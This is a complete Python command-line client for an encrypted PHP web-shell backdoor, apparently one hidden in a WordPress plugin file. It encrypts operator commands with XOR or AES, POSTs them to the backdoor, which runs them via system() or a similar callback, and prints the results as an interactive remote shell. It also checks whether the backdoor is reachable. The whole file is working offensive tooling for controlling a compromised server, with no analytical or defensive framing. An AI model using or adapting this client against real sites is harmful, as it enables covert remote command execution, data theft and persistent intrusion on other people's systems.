#!/usr/bin/env python3
"""
wpx_client.py - interactive shell for the WPXStrike encrypted PHP backdoor.

Sends raw commands from the user, encrypts them (XOR or AES-128-CBC) with the
shared key, POSTs them to the backdoor PHP file, and prints the decrypted
server output - i.e. a pseudo-TTY over HTTP.

The working directory is tracked client-side: `cd` is handled locally and every
command is prefixed with `cd <cwd> &&` so the stateless backdoor always runs in
the directory you last selected.

Examples:
    python3 wpx_client.py --url http://target/wp-content/plugins/hello.php \
        --cipher aes --key 'your-secret-key'
    python3 wpx_client.py --url ... --cipher xor --key 'secret'
    python3 wpx_client.py --url ... --cipher aes --key 'secret' --check
    python3 wpx_client.py --url ... --cipher aes --key 'secret' -c 'id; uname -a'

Interactive commands:
    help                 show this help
    exit / quit          leave the shell
    ! <local command>    run a command on YOUR machine (not the target)

Requirements: Python 3.6+. AES uses pycryptodome when installed, otherwise the
`openssl` CLI. XOR and plain need nothing extra.
"""

import argparse
import base64
import hashlib
import os
import posixpath
import shlex
import subprocess
import sys
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_PARAM = "l"      # base64 callback name ("system", "passthru", ...)
DEFAULT_CODE_PARAM = "ll"  # base64 (optionally encrypted) command
DEFAULT_CALLBACK = "system"


# --------------------------------------------------------------------------- #
#  Ciphers
# --------------------------------------------------------------------------- #

def b64e(data: bytes) -> str:
    return base64.b64encode(data).decode()


def b64d(data: str) -> bytes:
    return base64.b64decode(data.encode())


def xor_encrypt(data: bytes, key: str) -> bytes:
    k = key.encode()
    if not k:
        raise ValueError("empty key")
    return bytes(c ^ k[i % len(k)] for i, c in enumerate(data))


def _aes_key(key: str) -> bytes:
    return hashlib.sha256(key.encode()).digest()[:16]


def aes_encrypt(data: bytes, key: str) -> bytes:
    """Return raw IV(16) + AES-128-CBC ciphertext (PKCS#7)."""
    try:
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import pad
        iv = os.urandom(16)
        cipher = AES.new(_aes_key(key), AES.MODE_CBC, iv)
        return iv + cipher.encrypt(pad(data, AES.block_size))
    except ImportError:
        pass
    openssl = shutil_which("openssl")
    if not openssl:
        raise RuntimeError("AES requires pycryptodome or the openssl CLI")
    iv = os.urandom(16)
    proc = subprocess.run(
        [openssl, "enc", "-aes-128-cbc", "-K", _aes_key(key).hex(), "-iv", iv.hex()],
        input=data, capture_output=True,
    )
    if proc.returncode != 0:
        raise RuntimeError("openssl encryption failed: " + proc.stderr.decode(errors="replace"))
    return iv + proc.stdout


def encrypt_command(command: str, cipher: str, key: str) -> str:
    data = command.encode("utf-8")
    if cipher == "xor":
        return b64e(xor_encrypt(data, key))
    if cipher == "aes":
        return b64e(aes_encrypt(data, key))
    return b64e(data)  # "plain": base64 only


# --------------------------------------------------------------------------- #
#  HTTP
# --------------------------------------------------------------------------- #

def _ssl_ctx(insecure: bool):
    if not insecure:
        return None
    import ssl
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


def post(url: str, data: dict, timeout: float, insecure: bool = False) -> str:
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    ctx = _ssl_ctx(insecure)
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
            return resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as exc:
        return "HTTP %d: %s" % (exc.code, exc.read().decode("utf-8", errors="replace")[:500])
    except urllib.error.URLError as exc:
        return "Connection error: %s" % exc.reason


def exec_command(url, command, cipher, key, param, code_param, callback, timeout, insecure=False):
    payload = encrypt_command(command, cipher, key)
    return post(url, {
        param: b64e(callback.encode()),
        code_param: payload,
    }, timeout, insecure)


def check_backdoor(url, cipher, key, param, code_param, callback, timeout, insecure=False):
    """Send an encrypted `echo <token>` and report whether the backdoor echoes it back."""
    import secrets
    token = "t" + secrets.token_hex(4)
    payload = encrypt_command("echo %s" % token, cipher, key)
    out = post(url, {
        param: b64e(callback.encode()),
        code_param: payload,
    }, timeout, insecure)
    if token in out:
        print("[+] Backdoor reachable - command echoed the token")
        return True
    print("[-] Backdoor did not echo the token; response head:\n%s" % out[:300])
    return False


# --------------------------------------------------------------------------- #
#  Interactive shell
# --------------------------------------------------------------------------- #

HELP = """Commands:
  help                 show this help
  exit / quit          leave the shell
  cd [dir]             change directory (persists: ~ = start dir, - = previous)
  ! <local command>    run a command on YOUR machine
Everything else is sent (encrypted) to the target and executed there, always
from the current directory (state is kept by this client, not the server)."""


def _shq(path):
    """Single-quote a path for use inside a remote sh command."""
    return "'" + path.replace("'", "'\\''") + "'"


def _prompt_dir(cwd, home):
    return "~" if cwd == home else cwd


def _remote_pwd(url, cipher, key, param, code_param, callback, timeout, insecure=False):
    """Return the backdoor's real working directory, or None if unknown."""
    out = exec_command(url, "pwd", cipher, key, param, code_param, callback, timeout, insecure)
    out = (out or "").strip()
    if out.startswith("/") and "\n" not in out:
        return out
    return None


def _do_cd(url, arg, cwd, home, prev, cipher, key, param, code_param, callback, timeout, insecure=False):
    """Run `cd` on the target, resolve the new directory and return (cwd, prev)."""
    if arg == "-":
        target = prev
    elif arg in ("", "~"):
        target = home
    elif arg.startswith("/"):
        target = posixpath.normpath(arg)
    else:
        target = posixpath.normpath(posixpath.join(cwd, arg))
    chain = "cd %s && cd %s && pwd || echo CDERR" % (_shq(cwd), _shq(target))
    out = exec_command(url, chain, cipher, key, param, code_param, callback, timeout, insecure)
    out = (out or "").strip()
    if out == "CDERR" or not out.startswith("/"):
        print("cd: %s: no such file or directory" % (arg or ""))
        return cwd, prev
    new_prev, cwd = cwd, out.splitlines()[0].strip()
    if arg == "-":
        print(cwd)
    return cwd, new_prev


def interactive(url, cipher, key, param, code_param, callback, timeout, insecure=False):
    print("WPXStrike encrypted backdoor shell")
    print("  target : %s" % url)
    print("  cipher : %s" % cipher)
    print("  type 'help' for help, 'exit' to quit")
    cwd = _remote_pwd(url, cipher, key, param, code_param, callback, timeout, insecure) or "/"
    home = cwd
    prev = cwd
    while True:
        try:
            line = input("backdoor:%s$ " % _prompt_dir(cwd, home))
        except (EOFError, KeyboardInterrupt):
            print()
            break
        line = line.strip()
        if not line:
            continue
        if line in ("exit", "quit"):
            break
        if line == "help":
            print(HELP)
            continue
        if line.startswith("!"):
            cmd = line[1:].strip()
            try:
                subprocess.run(cmd, shell=True)
            except Exception as exc:  # noqa: BLE001
                print("local error: %s" % exc)
            continue
        if line == "cd" or line.startswith("cd "):
            parts = line.split(None, 1)
            arg = parts[1].strip() if len(parts) > 1 else ""
            cwd, prev = _do_cd(url, arg, cwd, home, prev,
                               cipher, key, param, code_param, callback, timeout, insecure)
            continue
        output = exec_command(url, "cd %s && %s" % (_shq(cwd), line),
                              cipher, key, param, code_param, callback, timeout, insecure)
        if output:
            print(output.rstrip("\n"))


# --------------------------------------------------------------------------- #
#  CLI
# --------------------------------------------------------------------------- #

def shutil_which(name):
    from shutil import which
    return which(name)


def main(argv=None):
    ap = argparse.ArgumentParser(description="Interactive shell for the WPXStrike encrypted PHP backdoor")
    ap.add_argument("--url", required=True, help="backdoor PHP URL (e.g. https://target/wp-content/plugins/hello.php)")
    ap.add_argument("--cipher", choices=("plain", "xor", "aes"), default="plain", help="command cipher (default: plain)")
    ap.add_argument("--key", default="", help="shared key used by the backdoor (required for xor/aes)")
    ap.add_argument("--param", default=DEFAULT_PARAM, help="callback parameter name (default: %s)" % DEFAULT_PARAM)
    ap.add_argument("--code-param", default=DEFAULT_CODE_PARAM, help="command parameter name (default: %s)" % DEFAULT_CODE_PARAM)
    ap.add_argument("--callback", default=DEFAULT_CALLBACK, help="PHP callback used to execute (default: system)")
    ap.add_argument("--check", action="store_true", help="verify backdoor reachability (token echo), then exit")
    ap.add_argument("-c", "--command", help="send a single command, print output, exit")
    ap.add_argument("--timeout", type=float, default=15.0, help="HTTP timeout in seconds (default: 15)")
    ap.add_argument("-k", "--insecure", action="store_true",
                    help="skip TLS certificate verification (for self-signed lab targets)")
    args = ap.parse_args(argv)

    if args.cipher in ("xor", "aes") and not args.key:
        ap.error("--key is required for cipher '%s'" % args.cipher)

    try:
        if args.check:
            sys.exit(0 if check_backdoor(args.url, args.cipher, args.key, args.param,
                                          args.code_param, args.callback, args.timeout, args.insecure) else 1)
        if args.command:
            print(exec_command(args.url, args.command, args.cipher, args.key,
                               args.param, args.code_param, args.callback, args.timeout,
                               args.insecure))
            return
        interactive(args.url, args.cipher, args.key, args.param, args.code_param,
                    args.callback, args.timeout, args.insecure)
    except KeyboardInterrupt:
        print("\n[!] Interrupted")
        sys.exit(130)


if __name__ == "__main__":
    main()
